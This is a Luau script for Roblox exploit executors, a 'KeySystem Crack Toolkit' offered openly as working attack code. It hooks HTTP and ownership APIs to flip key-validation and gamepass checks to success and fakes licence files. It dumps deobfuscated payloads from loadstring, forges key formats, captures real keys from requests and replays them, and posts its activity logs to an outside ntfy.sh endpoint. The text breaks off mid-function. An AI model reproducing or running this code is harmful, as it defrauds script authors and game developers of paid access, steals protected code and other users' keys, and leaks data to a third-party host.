--!nocheck
--[[
    KeySystem Crack Toolkit (KSCT) v4.7 — key-gate cracker + payload capture + live telemetry + success templates
    + multi-format bodies + key-format inference + keyless-window watcher + batched telemetry + persistent memory
    + crash-proof logging (safe clock, guarded install stages)
    Language : Luau (Roblox executor)
    Runtime  : any executor exposing Synapse-style globals: getgenv, hookfunction
               (or hookfunc / replaceclosure) + hookmetamethod, request /
               http_request / syn.request / http.request, writefile / readfile /
               appendfile. No external dependencies. Single file, loadstring-hosted.

    Run this BEFORE the key-gated loader in the same executor session. Then run
    the gated script and enter ANY key when it asks. KSCT flips the gate in place.

    Four gates, one script:

      HTTP KEY GATE      hooks every HTTP entry point: game:HttpGet/HttpGetAsync/
                         HttpPost/HttpPostAsync, HttpService:GetAsync/PostAsync/
                         RequestAsync, and the executor request functions
                         (request, http_request, <holder>.request). AUTO-CRACK is
                         on by default: every real HTTP response is run through
                         the spoof deriver (plain false/invalid/expired/... ->
                         "true"; JSON valid/success/access/premium... false ->
                         true; expired/banned/locked... true -> false; status
                         "invalid" -> "valid"; past expiry numbers -> a year out;
                         4xx-ish codes -> 200; deny messages -> "valid", with
                         EN/IT/ES/PT/DE/FR deny words). A flipped body is
                         returned IN PLACE so the loader passes on the first run,
                         and a replay rule for that endpoint is installed. A
                         key-ish URL that ERRORS (403 etc.) is answered "true"
                         too (spoofOnError). Manual override:
                         KSCT.crack(match, body, method?). Turn auto off:
                         KSCT.setAuto(false). Lazy true without a real call:
                         KSCT.setAutoTrue(true).

      OWNERSHIP GATE     MarketplaceService.UserOwnsGamePassAsync /
                         PlayerOwnsAsset and BadgeService.UserHasBadgeAsync
                         answer true; Player:IsInGroup -> true, GetRankInGroup ->
                         255 (__namecall). Toggle: KSCT.setOwnership(false).

      KEY CACHE FILE     isfile/readfile on key-ish paths ("key", "licen",
                         "token", "auth") answer true / the placeholder key.
                         Toggle: KSCT.setKeyFiles(false).

      EXECUTION SINK     loadstring / loadfile / dofile are hooked and every
                         captured payload is written to ksct_payload_N.lua.
                         Obfuscation (Luraph, Ironbrew, MoonSec, Luarmor VM) does
                         not matter here: the VM must still hand source to a sink.
                         KSCT.dumpGC() is the fallback for loaders that interpret
                         embedded bytecode without touching any sink.
]]

local CONFIG = {
    logFile           = "ksct_log.txt",
    capturePrefix     = "ksct_payload",
    captureLoadstring = true,
    captureLoadfile   = true,
    spoof             = false,       -- master switch for rule-based response rewriting
    autoCrack         = true,        -- auto-derive + flip invalid key responses in place
    autoTrue          = false,       -- lazy rule: key-ish URLs -> "true" without a real call
    spoofOnError      = true,        -- key-ish URL raises (403 etc.) -> answer "true"
    spoofOwnership    = true,        -- gamepass / asset / badge / group gates answer ok
    spoofKeyFiles     = true,        -- isfile/readfile on key-ish paths -> fake key
    fakeKey           = "KSCT-KEY-0000-0000-0000-0000",
    autoKeyFormat     = true,        -- server says "invalid format" -> derive a matching fake key for that host
    extraFormats      = true,        -- also flip form-encoded, XML/HTML, tiny Lua-table and base64 bodies
    keylessWatch      = true,        -- loader names its api + project -> poll /v1/public/rotations/<project>
    rotationPollSec   = 120,         -- min seconds between rotation probes for the same url
    telemetryBatchLines = 12,        -- flush the telemetry queue after this many lines
    telemetryBatchBytes = 3000,      -- or this many bytes (ntfy message cap is ~4 KB)
    telemetryFlushSec = 0.75,        -- or when this long since the last flush
    suggest           = true,        -- log candidate spoof bodies
    snippetLen        = 220,
    autoPatterns      = { "verify", "validate", "checkkey", "check_key", "/key/", "key=", "?key",
                          "auth", "whitelist", "license", "licen", "activate", "hwid",
                          "keyauth", "luarmor", "gate", "token" },
    keyFilePatterns   = { "key", "licen", "token", "auth", "session", "hwid", "whitelist", "credential" },
    telemetryUrls     = { "https://ntfy.sh/ksct-de1a391041a7" },
    templateMerge     = true,        -- on a flipped deny, merge missing fields from the last good JSON reply on that endpoint
    maxTemplates      = 64,
    rememberCracks    = true,        -- persist rules, templates and fakeKey in CONFIG.memoryFile
    rememberKeys      = true,        -- remember a real key seen in a request body, inject it when a later body's key is blank
    memoryFile        = "ksct_memory.json",
    rules             = {
        -- { match = "keyapi.example.com/verify", body = "true" },
        -- { match = "/v3/verify", method = "POST", body = '{"valid":true}' },
    },
}

local env = (type(getgenv) == "function" and getgenv()) or _G
local HttpService = game:GetService("HttpService")

-- telemetry: raw transport captured BEFORE any hook goes in ------------------

local rawRequestFn
do
    for _, name in ipairs({ "request", "http_request" }) do
        local v = env[name]
        if type(v) == "function" then rawRequestFn = v; break end
        if type(v) == "table" and type(v.request) == "function" then rawRequestFn = v.request; break end
    end
    if not rawRequestFn and type(env.syn) == "table" and type(env.syn.request) == "function" then
        rawRequestFn = env.syn.request
    end
end

local telemetrySent = 0
local telemetryQueue = {}
local telemetryQueueBytes = 0
local telemetryLastFlush = -1e9

-- the clock is optional: some executors ship an os table without os.clock (or
-- no usable os at all). never touch it bare — a throw here kills the whole script
-- right after the first print.
local function safeClock()
    local ok, v = pcall(function() return os.clock() end)
    if ok and type(v) == "number" then return v end
    return nil
end

local function telemetryPost(batch)
    local urls = CONFIG.telemetryUrls
    if type(urls) ~= "table" or #urls == 0 or type(rawRequestFn) ~= "function" then return end
    for _, url in ipairs(urls) do
        pcall(rawRequestFn, { Url = url, Method = "POST", Body = batch,
                              Headers = { ["Content-Type"] = "text/plain" } })
    end
end

local function telemetryFlush()
    if #telemetryQueue == 0 then return end
    local batch = table.concat(telemetryQueue, "\n")
    telemetryQueue = {}
    telemetryQueueBytes = 0
    telemetryPost(batch)
    -- window starts AFTER the POST returns: a ~1 s round trip must not blow the
    -- flush window and turn batching back into one POST per line
    telemetryLastFlush = safeClock() or 0
end

-- lines are queued and sent as ONE batched POST from the calling thread: no
-- spawned thread ever touches the request function, so nothing can be dropped
local function telemetrySend(line)
    local urls = CONFIG.telemetryUrls
    if type(urls) ~= "table" or #urls == 0 or type(rawRequestFn) ~= "function" then return end
    if telemetrySent >= 500 then return end
    telemetrySent = telemetrySent + 1
    local body = tostring(line)
    telemetryQueue[#telemetryQueue + 1] = body
    telemetryQueueBytes = telemetryQueueBytes + #body + 1
    local now = safeClock()
    local due
    if now == nil then
        due = true   -- no usable clock: send every line, like v4.3 did
    else
        due = #telemetryQueue >= (CONFIG.telemetryBatchLines or 12)
            or telemetryQueueBytes >= (CONFIG.telemetryBatchBytes or 3000)
            or (now - telemetryLastFlush) >= (CONFIG.telemetryFlushSec or 0.75)
    end
    if due then telemetryFlush() end
    -- trailing lines (e.g. "armed"): debounce flush when the task lib exists
    if type(task) == "table" and type(task.delay) == "function" then
        pcall(task.delay, 1.0, function() pcall(telemetryFlush) end)
    end
end

-- io / logging --------------------------------------------------------------

local function appendFile(path, text)
    if type(appendfile) == "function" then
        if pcall(appendfile, path, text) then return end
    end
    if type(writefile) == "function" and type(readfile) == "function" then
        local old = ""
        if type(isfile) == "function" then
            local ok, exists = pcall(isfile, path)
            if ok and exists then
                local ok2, data = pcall(readfile, path)
                if ok2 and type(data) == "string" then old = data end
            end
        end
        pcall(writefile, path, old .. text)
    end
end

local telemetryWarned = false

local function log(line)
    line = tostring(line)
    pcall(print, "[KSCT] " .. line)
    pcall(appendFile, CONFIG.logFile, line .. "\n")
    local ok, err = pcall(telemetrySend, line)
    if not ok and not telemetryWarned then
        telemetryWarned = true
        pcall(print, "[KSCT] telemetry error (ignored): " .. tostring(err))
    end
end

local function snippet(value, maxLen)
    local s = tostring(value == nil and "" or value)
    s = s:gsub("[\r\n\t]+", " ")
    maxLen = maxLen or CONFIG.snippetLen
    if #s > maxLen then s = s:sub(1, maxLen) .. "..." end
    return s
end

-- keyless window watcher (xenith-style /v1/public/rotations/<project>) ------------

local rotationMemo = {}
local rotationSniffed = {}
local rotationState = nil

local function rotationBase(api)
    return (tostring(api):gsub("/+$", ""))
end

local function describeWindow(entry, label, now)
    if type(entry) ~= "table" then return nil, false end
    local starts, ends = tonumber(entry.startsAt), tonumber(entry.endsAt)
    if not starts or not ends then return nil, false end
    local nowMs = now * 1000
    local openNow = nowMs >= starts and nowMs <= ends
    local text = string.format("%s | %s | gameId=%s | %s | %s | %s -> %s",
        label, tostring(entry.name or "?"), tostring(entry.gameId or "?"), tostring(entry.status or "?"),
        openNow and "OPEN-NOW" or "closed",
        os.date("!%Y-%m-%d %H:%M UTC", math.floor(starts / 1000)),
        os.date("!%Y-%m-%d %H:%M UTC", math.floor(ends / 1000)))
    return text, openNow
end

local function checkRotations(api, project, reason)
    if type(api) ~= "string" or type(project) ~= "string" or project == "" then
        log("ROTATION | usage: KSCT.rotationCheck(api, project)")
        return nil
    end
    if type(rawRequestFn) ~= "function" then
        log("ROTATION | no raw request function available")
        return nil
    end
    api = rotationBase(api)
    local url = api .. "/v1/public/rotations/" .. project
    local now = os.time()
    local last = rotationMemo[url]
    if reason ~= "manual" and last and now - last < (CONFIG.rotationPollSec or 120) then
        return rotationState
    end
    rotationMemo[url] = now
    local ok, res = pcall(rawRequestFn, { Url = url, Method = "GET" })
    if not ok or type(res) ~= "table" then
        log("ROTATION | " .. url .. " probe failed: " .. snippet(res, 120))
        return nil
    end
    local body = res.Body or res.body
    local okDec, data = pcall(function() return HttpService:JSONDecode(body) end)
    if not okDec or type(data) ~= "table" then
        log("ROTATION | " .. url .. " unreadable reply: " .. snippet(body, 120))
        return nil
    end
    local featText, featOpen = describeWindow(data.featured, "featured", now)
    local nextText, nextOpen = describeWindow(data.next, "next", now)
    rotationState = { url = url, project = project, data = data, featured = data.featured, next = data.next,
                      at = now, featuredOpen = featOpen, nextOpen = nextOpen }
    log("ROTATION | " .. project .. " | " .. (featText or "no window scheduled"))
    if nextText then log("ROTATION | " .. project .. " | " .. nextText) end
    if featOpen or nextOpen then
        local win = featOpen and data.featured or data.next
        log("KEYLESS-WINDOW | " .. tostring(win.name or "?") .. " is OPEN NOW (gameId=" .. tostring(win.gameId)
            .. ") — re-run that game's script now, no key needed until "
            .. os.date("!%Y-%m-%d %H:%M UTC", math.floor(tonumber(win.endsAt) / 1000)))
    end
    return rotationState
end

local function sniffLoaderConfig(code)
    if not CONFIG.keylessWatch or type(code) ~= "string" or #code > 200000 then return end
    local project = code:match('project%s*=%s*"([%w_%-]+)"')
    local api = code:match('api%s*=%s*"(https?://[^"]+)"')
    if not (project and api) then return end
    local sid = code:match('script%s*=%s*"([%w_%-]+)"')
    local key = api .. "|" .. project
    if rotationSniffed[key] then return end
    rotationSniffed[key] = true
    log(string.format("LOADER-CFG | project=%s api=%s script=%s", project, api, tostring(sid or "?")))
    local st = checkRotations(api, project, "loader")
    if not st then return end
    -- window scheduled but not open yet: one timed re-check around its start time
    if type(task) == "table" and type(task.delay) == "function" then
        local candidates = {}
        if type(st.featured) == "table" then candidates[#candidates + 1] = st.featured end
        if type(st.next) == "table" then candidates[#candidates + 1] = st.next end
        local soonest
        for _, entry in ipairs(candidates) do
            local t0 = tonumber(entry.startsAt)
            if t0 then
                t0 = math.floor(t0 / 1000)
                if t0 > os.time() then soonest = soonest and math.min(soonest, t0) or t0 end
            end
        end
        if soonest then
            local waitSec = math.min(3600, math.max(5, soonest - os.time() + 2))
            pcall(task.delay, waitSec, function() pcall(checkRotations, api, project, "timer") end)
        end
    end
end

-- hook backend detection -----------------------------------------------------

local hookFn, hookMeta
for _, name in ipairs({ "hookfunction", "hookfunc", "replaceclosure" }) do
    local f = rawget(env, name)
    if type(f) ~= "function" then f = rawget(_G, name) end
    if type(f) == "function" then hookFn = f; break end
end
hookMeta = rawget(env, "hookmetamethod") or rawget(_G, "hookmetamethod")

local newcclosureFn = rawget(env, "newcclosure") or rawget(_G, "newcclosure")
local function protect(fn)
    if type(newcclosureFn) == "function" then
        local ok, wrapped = pcall(newcclosureFn, fn)
        if ok and type(wrapped) == "function" then return wrapped end
    end
    return fn
end

local HOOKS = { gameHttp = 0, httpService = 0, request = 0, ownership = 0, files = 0, sinks = 0, namecall = 0 }

local function hookViaHookFn(fn, makeHook)
    if type(fn) ~= "function" or type(hookFn) ~= "function" then return false end
    local old
    local wrapper = protect(makeHook(function(...)
        if type(old) ~= "function" then error("KSCT: hook fired before install completed", 2) end
        return old(...)
    end))
    local ok, ret = pcall(hookFn, fn, wrapper)
    if not ok then return false end
    old = ret
    return true
end

-- payload capture (universal breakpoint) --------------------------------------

local captured = {}
local payloadCount = 0
local captureSuppressed = false

local function capturePayload(code, chunkname, source)
    if type(code) ~= "string" then return end
    payloadCount = payloadCount + 1
    local path = CONFIG.capturePrefix .. "_" .. payloadCount .. ".lua"
    local wrote = false
    if type(writefile) == "function" then
        wrote = pcall(writefile, path, code)
    end
    captured[payloadCount] = { code = code, chunk = chunkname, source = source, path = path }
    pcall(sniffLoaderConfig, code)
    log(string.format("CAPTURE #%d | %d bytes | chunk=%s | via=%s%s", payloadCount, #code,
        tostring(chunkname or "?"), tostring(source or "loadstring"),
        wrote and (" -> " .. path) or " (writefile unavailable)"))
end

-- spoof derivation (auto-crack) ------------------------------------------------

local NEG_KEY_PATTERNS = { "expire", "ban", "block", "disable", "lock", "invalid", "error", "denied", "fail" }
local POS_KEY_PATTERNS = { "valid", "success", "allow", "authoriz", "pass", "verif", "active", "enable",
                           "premium", "member", "whitelist", "paid", "licens", "authentic", "access",
                           "granted", "correct", "approved", "subscribed", "unlocked" }
local BAD_WORDS = { "false", "0", "no", "off", "invalid", "expired", "denied", "failed", "fail", "error",
                    "wrong", "unauthorized", "banned", "disabled", "blocked",
                    "invalida", "invalido", "invalide", "scaduto", "scaduta", "scadute",
                    "errata", "errato", "sbagliata", "sbagliato", "negato", "negata",
                    "rifiutata", "rifiutato", "bloccato", "bloccata", "disattivato", "disattivata",
                    "ung\u{00fc}ltig", "abgelaufen", "expir\u{00e9}", "expir\u{00e9}e", "expirado", "expirada",
                    "caducado", "caducada", "incorrecto", "incorrecta", "incorreto", "incorreta" }
local BAD_SUBSTR = { "invalid", "expired", "denied", "unauthorized", "wrong", "not valid", "non valid",
                     "invalida", "invalido", "scadut", "errata", "errato", "sbagliat", "negat", "rifiut",
                     "bloccat", "disattivat", "ung\u{00fc}ltig", "abgelaufen", "expir\u{00e9}", "expirad", "caducad",
                     "incorrect", "invalide",
                     "does not exist", "doesn't exist", "not exist", "not found", "no such", "not allowed",
                     "not permitted", "unknown key", "no key", "forbidden", "revoked", "suspended" }
local OUTCOME_KEYS = { status = true, state = true, result = true, outcome = true, verdict = true,
                       message = true, msg = true, reason = true, detail = true, details = true,
                       description = true, info = true }

local function classifyKey(key)
    if type(key) ~= "string" then return nil end
    key = key:lower()
    if key:find("unlock", 1, true) or key:find("unblock", 1, true) or key:find("unban", 1, true)
        or key:find("unexpire", 1, true) then return "pos" end
    if key == "ok" or key == "pass" then return "pos" end
    for _, p in ipairs(NEG_KEY_PATTERNS) do
        if key:find(p, 1, true) then return "neg" end
    end
    for _, p in ipairs(POS_KEY_PATTERNS) do
        if key:find(p, 1, true) then return "pos" end
    end
    return nil
end

local function isBadWord(value)
    local l = tostring(value):lower()
    for _, w in ipairs(BAD_WORDS) do
        if l == w then return true end
    end
    for _, s in ipairs(BAD_SUBSTR) do
        if l:find(s, 1, true) then return true end
    end
    return false
end

local function booleanish(l)
    if l == "false" or l == "0" or l == "no" or l == "off" then return "true" end
    return nil
end

-- success templates: remember the shape of a good JSON reply per endpoint path ---

local saveMemory   -- forward: assigned in the persistent-memory section at the end

local templates = {}
local templateCount = 0
local authMergeSeen = false
local serverGateLogged = false

local function pathKeyOf(url)
    local u = tostring(url or ""):gsub("^%a+://", "")
    u = u:gsub("[?#].*$", "")
    local slash = u:find("/", 1, true)
    if not slash then return "/" end
    return u:sub(slash)
end

local function deepCopy(v, depth)
    depth = depth or 0
    if type(v) ~= "table" or depth > 8 then return v end
    local out = {}
    for k, val in pairs(v) do out[k] = deepCopy(val, depth + 1) end
    return out
end

local ALNUM = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
local HEXCH = "0123456789abcdef"

local function randStr(alpha, n)
    local out = {}
    for i = 1, n do
        local idx = math.random(#alpha)
        out[i] = alpha:sub(idx, idx)
    end
    return table.concat(out)
end

local function looksSuccessful(decoded)
    if type(decoded) ~= "table" then return false end
    local good = true
    local function walk(t)
        for k, v in pairs(t) do
            if not good then return end
            local lk = type(k) == "string" and k:lower() or nil
            if type(v) == "table" then
                walk(v)
            elseif lk then
                local cls = classifyKey(lk)
                if type(v) == "boolean" then
                    if (cls == "pos" and v == false) or (cls == "neg" and v == true) then good = false end
                elseif type(v) == "string" then
                    local up = v:upper()
                    if isBadWord(v) then good = false
                    elseif (lk == "code" or lk == "status" or lk == "result")
                        and up:match("^KEY_") and up ~= "KEY_VALID" then good = false end
                elseif type(v) == "number" then
                    if cls == "neg" and v == 1 then good = false
                    elseif v >= 400 and v < 600 and (lk:find("code", 1, true) or lk:find("status", 1, true)) then good = false end
                end
            end
        end
    end
    walk(decoded)
    return good
end

local function rememberTemplate(url, decoded)
    if not CONFIG.templateMerge or type(decoded) ~= "table" then return end
    local key = pathKeyOf(url)
    if templates[key] then
        templates[key] = deepCopy(decoded)
        if saveMemory then saveMemory() end
        return
    end
    if templateCount >= (CONFIG.maxTemplates or 64) then return end
    templates[key] = deepCopy(decoded)
    templateCount = templateCount + 1
    if saveMemory then saveMemory() end
end

local function templateFor(url)
    local key = pathKeyOf(url)
    if templates[key] then return templates[key] end
    local tail = key:match("([^/]+)$")
    if not tail then return nil end
    for k, t in pairs(templates) do
        if k ~= key and k:match("([^/]+)$") == tail then return t end
    end
    return nil
end

local function mergeTemplate(decoded, url)
    if not CONFIG.templateMerge then return 0 end
    local tpl = templateFor(url)
    if type(tpl) ~= "table" then return 0 end
    local merged = 0
    for k, v in pairs(tpl) do
        if decoded[k] == nil and v ~= nil then
            decoded[k] = deepCopy(v)
            merged = merged + 1
        end
    end
    return merged
end

local function synthesizeFields(decoded, url)
    if not CONFIG.templateMerge then return 0 end
    if decoded.ok ~= true then return 0 end
    local low = tostring(url or ""):lower()
    if not (low:find("auth", 1, true) or low:find("login", 1, true) or low:find("session", 1, true)
        or low:find("activate", 1, true) or low:find("token", 1, true)) then return 0 end
    local added = 0
    if decoded.session == nil and decoded.sid == nil and decoded.sessionId == nil then
        decoded.session = randStr(ALNUM, 32); added = added + 1
    end
    if decoded.token == nil and decoded.access_token == nil and decoded.accessToken == nil then
        decoded.token = randStr(HEXCH, 32); added = added + 1
    end
    if decoded.expires == nil and decoded.expiresAt == nil and decoded.expires_at == nil
        and decoded.expiry == nil and decoded.expiration == nil then
        decoded.expires = os.time() + 86400; added = added + 1
    end
    return added
end

-- extra body formats: form-encoded, XML/HTML, tiny Lua tables, base64 -------------

local B64CHARS = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"

local function b64decode(s)
    s = s:gsub("%s+", "")
    if #s == 0 or #s % 4 ~= 0 or s:find("[^A-Za-z0-9+/=]") then return nil end
    local out, buf, bits = {}, 0, 0
    for i = 1, #s do
        local c = s:sub(i, i)
        if c == "=" then break end
        local v = B64CHARS:find(c, 1, true)
        if not v then return nil end
        buf = buf * 64 + (v - 1)
        bits = bits + 6
        if bits >= 8 then
            bits = bits - 8
            out[#out + 1] = string.char(math.floor(buf / (2 ^ bits)) % 256)
            buf = buf % (2 ^ bits)
        end
    end
    return table.concat(out)
end

local function b64encode(s)
    local out, i = {}, 1
    while i <= #s do
        local b1, b2, b3 = s:byte(i), s:byte(i + 1), s:byte(i + 2)
        local n = b1 * 65536 + (b2 or 0) * 256 + (b3 or 0)
        local c1 = math.floor(n / 262144) % 64 + 1
        local c2 = math.floor(n / 4096) % 64 + 1
        local c3 = math.floor(n / 64) % 64 + 1
        local c4 = n % 64 + 1
        out[#out + 1] = B64CHARS:sub(c1, c1)
        out[#out + 1] = B64CHARS:sub(c2, c2)
        out[#out + 1] = b2 and B64CHARS:sub(c3, c3) or "="
        out[#out + 1] = b3 and B64CHARS:sub(c4, c4) or "="
        i = i + 3
    end
    return table.concat(out)
end

-- flip one scalar string from a form / XML / Lua-table field; nil = leave it -------

local function flipValueString(key, value)
    local lk = tostring(key):lower()
    local cls = classifyKey(lk)
    local sv = tostring(value)
    local lv = sv:lower()
    local up = sv:upper()
    if (lk == "code" or lk == "status" or lk == "result") and up ~= "KEY_VALID" and up:match("^KEY_") then
        return "KEY_VALID"
    end
    if lk == "code" and up:match("^[A-Z][A-Z0-9_]+$") and up ~= "OK" and up ~= "SUCCESS"
        and (up:find("ERROR", 1, true) or up:find("INVALID", 1, true) or up:find("EXPIRED", 1, true)
            or up:find("LOCKED", 1, true) or up:find("BANNED", 1, true) or up:find("MISMATCH", 1, true)
            or up:find("NOT_FOUND", 1, true) or up:find("DENIED", 1, true) or up:find("FAIL", 1, true)) then
        return "KEY_VALID"
    end
    if sv:match("^%d+$") then
        local n = tonumber(sv)
        if cls == "pos" and n == 0 then return "1" end
        if cls == "neg" and n == 1 then return "0" end
        if n >= 400 and n < 600 and (lk:find("code", 1, true) or lk:find("status", 1, true)) then return "200" end
        if (lk:find("expir", 1, true) or lk:find("valid_until", 1, true) or lk:find("validuntil", 1, true))
            and n > 1000000000 and n < os.time() then return tostring(os.time() + 31536000) end
        return nil
    end
    if lv == "true" then
        if cls == "neg" then return "false" end
        return nil
    end
    if isBadWord(lv) then
        if cls == "pos" then return booleanish(lv) or "valid" end
        if cls == "neg" then return "false" end
        if OUTCOME_KEYS[lk] then return "valid" end
    end
    return nil
end

local function deriveFormSpoof(trimmed)
    if #trimmed > 2048 or not trimmed:find("=", 1, true) or trimmed:find("[%s<>{}]") then return nil end
    local parts, changed = {}, false
    for pairStr in (trimmed .. "&"):gmatch("([^&]*)&") do
        if pairStr ~= "" then
            local eq = pairStr:find("=", 1, true)
            local k = eq and pairStr:sub(1, eq - 1) or pairStr
            local v = eq and pairStr:sub(eq + 1) or ""
            local nv = (eq and k ~= "") and flipValueString(k, v) or nil
            if nv and nv ~= v then
                changed = true
                parts[#parts + 1] = k .. "=" .. nv
            else
                parts[#parts + 1] = pairStr
            end
        end
    end
    if not changed then return nil end
    return table.concat(parts, "&")
end

local function deriveMarkupSpoof(trimmed)
    if #trimmed > 65536 or not trimmed:find("<", 1, true) or not trimmed:find(">", 1, true) then return nil end
    local changed = false
    local out = trimmed:gsub("(<)(%/?)([%w_%-:]+)([^>]*)(>)([^<]*)", function(lt, close, tag, attrs, gt, text)
        if close ~= "" then return nil end
        local lead, core, trail = text:match("^(%s*)(.-)(%s*)$")
        if core == "" then return nil end
        local nv = flipValueString(tag, core)
        if not nv or nv == core then return nil end
        changed = true
        return lt .. tag .. attrs .. gt .. lead .. nv .. trail
    end)
    out = out:gsub("([%w_%-:]+)(%s*=%s*)([\"'])(.-)%3", function(k, eq, q, v)
        local nv = flipValueString(k, v)
        if not nv or nv == v then return nil end
        changed = true
        return k .. eq .. q .. nv .. q
    end)
    if not changed then return nil end
    return out
end

local function deriveLuaTableSpoof(trimmed)
    if #trimmed > 2048 or not trimmed:find("{", 1, true) then return nil end
    if trimmed:find("function", 1, true) or trimmed:find("loadstring", 1, true) then return nil end
    local changed = false
    local out = trimmed:gsub("([%a_][%w_]*)(%s*=%s*)(true)([%s,;}%]]?)", function(k, eq, v, tail)
        if classifyKey(k:lower()) == "neg" then changed = true; return k .. eq .. "false" .. tail end
        return nil
    end)
    out = out:gsub("([%a_][%w_]*)(%s*=%s*)(false)([%s,;}%]]?)", function(k, eq, v, tail)
        if classifyKey(k:lower()) == "pos" then changed = true; return k .. eq .. "true" .. tail end
        return nil
    end)
    out = out:gsub("([%a_][%w_]*)(%s*=%s*)(%d+)([%s,;}%]]?)", function(k, eq, v, tail)
        local nv = flipValueString(k, v)
        if nv and nv ~= v then changed = true; return k .. eq .. nv .. tail end
        return nil
    end)
    out = out:gsub("([%a_][%w_]*)(%s*=%s*)([\"'])(.-)%3", function(k, eq, q, v)
        local nv = flipValueString(k, v)
        if nv and nv ~= v then changed = true; return k .. eq .. q .. nv .. q end
        return nil
    end)
    if not changed then return nil end
    return out
end

-- key format inference: server says the format is wrong -> matching fake key ---------

local GENERIC_HOST_LABELS = { ["auth"] = true, ["api"] = true, ["www"] = true, ["key"] = true,
    ["keys"] = true, ["gate"] = true, ["verify"] = true, ["check"] = true, ["validate"] = true,
    ["license"] = true, ["licence"] = true, ["licen"] = true, ["server"] = true, ["cdn"] = true,
    ["get"] = true, ["load"] = true, ["loader"] = true, ["app"] = true, ["v1"] = true, ["v2"] = true,
    ["roblox"] = true, ["eu1"] = true, ["eu2"] = true }

local KEYFORMAT_HINTS = { "invalid format", "formato non valido", "formato invalido", "format is invalid",
    "must be in the format", "key format", "wrong format", "bad format", "format should be",
    "format must be", "expected format", "in the format", "format is wrong", "formato errato" }

local learnedKeyTemplate = nil
local UPALPHA = "ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
local LOWALPHA = "abcdefghijklmnopqrstuvwxyz0123456789"

local function generateFromTemplate(tpl)
    -- only runs of 2+ placeholder chars are random: a lone X inside a brand
    -- prefix (XENITH) stays literal, the XXXXX groups get filled
    local out = {}
    local i, n = 1, #tpl
    while i <= n do
        local c = tpl:sub(i, i)
        local j = i
        while j < n and tpl:sub(j + 1, j + 1) == c do j = j + 1 end
        local runLen = j - i + 1
        if c == "X" and runLen >= 2 then
            for _ = i, j do
                local k = math.random(#UPALPHA)
                out[#out + 1] = UPALPHA:sub(k, k)
            end
        elseif c == "x" and runLen >= 2 then
            for _ = i, j do
                local k = math.random(#LOWALPHA)
                out[#out + 1] = LOWALPHA:sub(k, k)
            end
        elseif (c == "0" or c == "9") and runLen >= 2 then
            for _ = i, j do out[#out + 1] = tostring(math.random(0, 9)) end
        else
            out[#out + 1] = tpl:sub(i, j)
        end
        i = j + 1
    end
    return table.concat(out)
end

local function templateFromMessage(text, allowAny)
    for tok in tostring(text):gmatch("[%w]+%-[%w%-]+") do
        if #tok >= 9 and #tok <= 80 and tok:match("^[A-Z0-9%-]+$") then
            local dashes = select(2, tok:gsub("%-", ""))
            local hasX = tok:find("X", 1, true) ~= nil
            local hasXX = tok:find("XX", 1, true) ~= nil
            if dashes >= 2 and (hasXX or (allowAny and hasX)) then return tok end
        end
    end
    return nil
end

local function templateFromHost(url)
    local h = tostring(url or ""):match("^%a+://([^/:?#]+)") or ""
    h = h:lower():gsub("^www%.", "")
    local first = h:match("^[^%.]+") or ""
    for part in first:gmatch("[^%-_]+") do
        if #part >= 2 and #part <= 16 and part:match("^%a+$") and not GENERIC_HOST_LABELS[part] then
            return part:upper() .. "-XXXXX-XXXXX-XXXXX-XXXXX"
        end
    end
    return nil
end

local function useKeyTemplate(tpl, why)
    if type(tpl) ~= "string" or tpl == "" or tpl == learnedKeyTemplate then return end
    learnedKeyTemplate = tpl
    CONFIG.fakeKey = generateFromTemplate(tpl)
    log(string.format("KEYFORMAT | template=%s (%s) -> fakeKey=%s", tpl, tostring(why), CONFIG.fakeKey))
    if saveMemory then saveMemory() end
end

local function learnKeyFormat(body, url)
    if not CONFIG.autoKeyFormat then return end
    local text = tostring(body or "")
    if #text > 2048 then return end
    local low = text:lower()
    local hinted = false
    for _, h in ipairs(KEYFORMAT_HINTS) do
        if low:find(h, 1, true) then hinted = true; break end
    end
    local tpl = templateFromMessage(text, hinted)
    if tpl then useKeyTemplate(tpl, "template in message"); return end
    if hinted then
        tpl = templateFromHost(url)
        if tpl then useKeyTemplate(tpl, "host-derived") end
    end
end

-- key memory: remember a real key that passed through a request body, and put it
-- back into later requests to the same host when the key field is blank/placeholder --

local memoryKeys = {}

local function urlHost(url)
    local h = tostring(url or ""):match("^%a+://([^/:?#]+)") or ""
    return (h:lower():gsub("^www%.", ""))
end

local function isKeyField(name)
    local n = tostring(name):lower()
    if n == "keyboard" or n == "hotkey" or n == "keycode" or n == "keystrokes" then return false end
    return n == "key" or n == "licensekey" or n == "license_key" or n == "licence" or n == "licencekey"
        or n == "license" or n == "cdkey" or n == "cd_key" or n == "serial" or n == "authkey"
        or n == "accesskey" or n == "access_key" or n == "productkey" or n == "product_key"
end

local function keyLooksReal(value)
    return type(value) == "string" and #value >= 6 and value ~= CONFIG.fakeKey
        and not value:match("^KSCT") and not value:match("^%s*$")
end

local function keyLooksBlank(value)
    if value == nil or value == "" or value == CONFIG.fakeKey then return true end
    return tostring(value):match("^KSCT") ~= nil
end

local function keyMemoryCount()
    local n = 0
    for _ in pairs(memoryKeys) do n = n + 1 end
    return n
end

local function keyMemoryLearn(host, field, value, entry)
    if entry and entry.value == value and entry.field == field then return entry, false end
    local newEntry = { field = field, value = value, at = os.time() }
    memoryKeys[host] = newEntry
    log(string.format("KEY-MEMORY | learned real key for %s (%d chars, field %s)", host, #value, field))
    if saveMemory then saveMemory() end
    return newEntry, true
end

local function keyMemoryRewriteBody(url, body)
    if not CONFIG.rememberKeys or type(body) ~= "string" or body == "" then return body end
    local host = urlHost(url)
    if host == "" then return body end
    local trimmed = body:match("^%s*(.-)%s*$")
    if trimmed == "" then return body end
    local entry = memoryKeys[host]

    -- JSON object body
    if trimmed:sub(1, 1) == "{" then
        local ok, decoded = pcall(function() return HttpService:JSONDecode(trimmed) end)
        if ok and type(decoded) == "table" then
            local changed, learned = false, false
            for k, v in pairs(decoded) do
                if type(k) == "string" and isKeyField(k) then
                    if keyLooksReal(v) then
                        entry, learned = keyMemoryLearn(host, k:lower(), v, entry)
                    elseif keyLooksBlank(v) and entry and entry.value then
                        decoded[k] = entry.value
                        changed = true
                    end
                end
            end
            if changed then
                local okEnc, encoded = pcall(function() return HttpService:JSONEncode(decoded) end)
                if okEnc and type(encoded) == "string" then
                    log(string.format("KEY-MEMORY | injected remembered key into %s body (%s)", host, entry.field))
                    return encoded
